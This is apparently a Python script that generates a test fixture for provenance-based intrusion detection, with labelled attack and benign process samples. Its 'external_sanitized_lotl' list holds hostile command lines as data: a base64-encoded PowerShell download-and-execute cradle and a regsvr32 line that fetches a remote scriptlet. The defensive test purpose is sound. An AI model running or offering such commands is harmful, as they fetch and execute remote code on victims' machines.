"""Generate a deterministic multi-OS provenance entity fixture for ProvFrame & SPIDER-Clean tests.

Reads representative real entities across all 16 campaigns in `ground_truth/orthrus/`
plus sanitized external LOLBAS/GTFOBins & benign enterprise admin commands,
and saves them to `tests/fixtures/prov_frame_multios_fixture.json`.
"""

import ast
import csv
import glob
import json
import os


REPO_ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", ".."))
GT_ROOT = os.path.join(REPO_ROOT, "ground_truth", "orthrus")
OUT_PATH = os.path.join(os.path.dirname(__file__), "prov_frame_multios_fixture.json")


def collect_gt_samples(max_per_campaign: int = 25):
    campaigns = {}
    all_records = []
    if not os.path.isdir(GT_ROOT):
        return campaigns, all_records

    for ds in sorted(os.listdir(GT_ROOT)):
        ds_dir = os.path.join(GT_ROOT, ds)
        if not os.path.isdir(ds_dir):
            continue
        entries = []
        seen = set()
        for csv_path in sorted(glob.glob(os.path.join(ds_dir, "*.csv"))):
            with open(csv_path, errors="ignore") as fh:
                for row in csv.reader(fh):
                    if len(row) < 2:
                        continue
                    try:
                        d = ast.literal_eval(row[1])
                    except Exception:
                        continue
                    if not isinstance(d, dict) or not d:
                        continue
                    ntype, nlabel = next(iter(d.items()))
                    nlabel = str(nlabel)
                    key = (ntype, nlabel)
                    if key in seen:
                        continue
                    seen.add(key)
                    rec = {"dataset": ds, "node_type": ntype, "label": nlabel}
                    entries.append(rec)
                    all_records.append(rec)
        campaigns[ds] = entries[:max_per_campaign]
    return campaigns, all_records


def build_fixture():
    campaigns, all_records = collect_gt_samples(max_per_campaign=25)

    worked_examples = [
        {
            "id": "ex1_cadets_bare_trojan",
            "node_type": "subject",
            "label": "None vUgefal",
            "expected": {
                "r1_core_role": "untrusted_exec",
                "r2_trust_boundary": "NO_PATH",
                "r3_op_modifiers": ["[BARE_PROC]"],
                "r5_contains": ["ENT_HIGH", "RAND_NAME"],
            },
        },
        {
            "id": "ex2_fivedirections_temp_trojan",
            "node_type": "subject",
            "label": r'None "C:\Users\admin\AppData\Local\Temp\ctfhost2.exe"',
            "expected": {
                "r1_core_role": "untrusted_exec",
                "r2_trust_boundary": "USER_WRITABLE_TMP",
                "r3_op_modifiers": ["[BARE_PROC]"],
            },
        },
        {
            "id": "ex3_carbanak_lotl_script",
            "node_type": "subject",
            "label": r'c:\windows\system32\wscript.exe "C:\Users\admin\AppData\Roaming\TransBaseOdbcDriver\starter.vbs"',
            "expected": {
                "r1_core_role": "scripting",
                "r2_trust_boundary": "OS_IMMUTABLE_SYS",
                "r3_contains": ["SENSITIVE_ARG", "EXEC_IN_DATA_ZONE"],
            },
        },
        {
            "id": "ex4_optc_h501_netflow",
            "node_type": "netflow",
            "label": "142.20.57.246:53886->202.6.172.98:443",
            "expected": {
                "r1_core_role": "port_http_s",
                "r2_trust_boundary": "PUBLIC_WAN",
                "r3_contains": ["EPH_TO_PRIVILEGED", "CROSS_SUBNET"],
            },
        },
        {
            "id": "ex5_benign_enterprise_admin",
            "node_type": "subject",
            "label": r'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -NoProfile -WindowStyle Hidden -File C:\ProgramData\CorpUpdate\check.ps1',
            "expected": {
                "r1_core_role": "shell",
                "r2_trust_boundary": "OS_IMMUTABLE_SYS",
                "r3_contains": ["STEALTH_BG"],
            },
        },
    ]

    benign_admin_samples = [
        {
            "node_type": "subject",
            "label": r'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -NoProfile -NonInteractive -WindowStyle Hidden -File C:\ProgramData\CorpUpdate\check.ps1',
        },
        {
            "node_type": "subject",
            "label": r'C:\Users\alice\AppData\Local\Temp\ZoomInstallerFull.exe /silent',
        },
        {
            "node_type": "subject",
            "label": r'/usr/bin/python3 /opt/monitoring/health_check.py --interval 60',
        },
        {
            "node_type": "subject",
            "label": r'C:\Windows\System32\csrss.exe ObjectDirectory=\Windows',
        },
    ]

    external_sanitized_lotl = [
        {
            "node_type": "subject",
            "label": r'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -nop -w hidden -ep bypass -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADIALgAxADYAOAAuADEALgAxADAALwBhAC4AcABzADEAJwApAA==',
        },
        {
            "node_type": "subject",
            "label": r'/bin/dash /bin/sh -c ./gtcache &>/dev/null &',
        },
        {
            "node_type": "subject",
            "label": r'C:\Windows\System32\regsvr32.exe /s /n /u /i:http://198.51.100.42/payload.sct scrobj.dll',
        },
        {
            "node_type": "file",
            "label": r'C:\Users\bob\Documents\invoice_2026.pdf.exe',
        },
        {
            "node_type": "file",
            "label": r'/tmp/.pEja72mA',
        },
    ]

    payload = {
        "meta": {
            "num_campaigns": len(campaigns),
            "total_unique_gt_entities": len(all_records),
            "sampled_gt_entities": sum(len(v) for v in campaigns.values()),
        },
        "worked_examples": worked_examples,
        "benign_admin_samples": benign_admin_samples,
        "external_sanitized_lotl": external_sanitized_lotl,
        "campaigns": campaigns,
    }
    with open(OUT_PATH, "w", encoding="utf-8") as fh:
        json.dump(payload, fh, indent=2, ensure_ascii=False)
    print(f"Wrote {OUT_PATH}: {payload['meta']}")


if __name__ == "__main__":
    build_fixture()
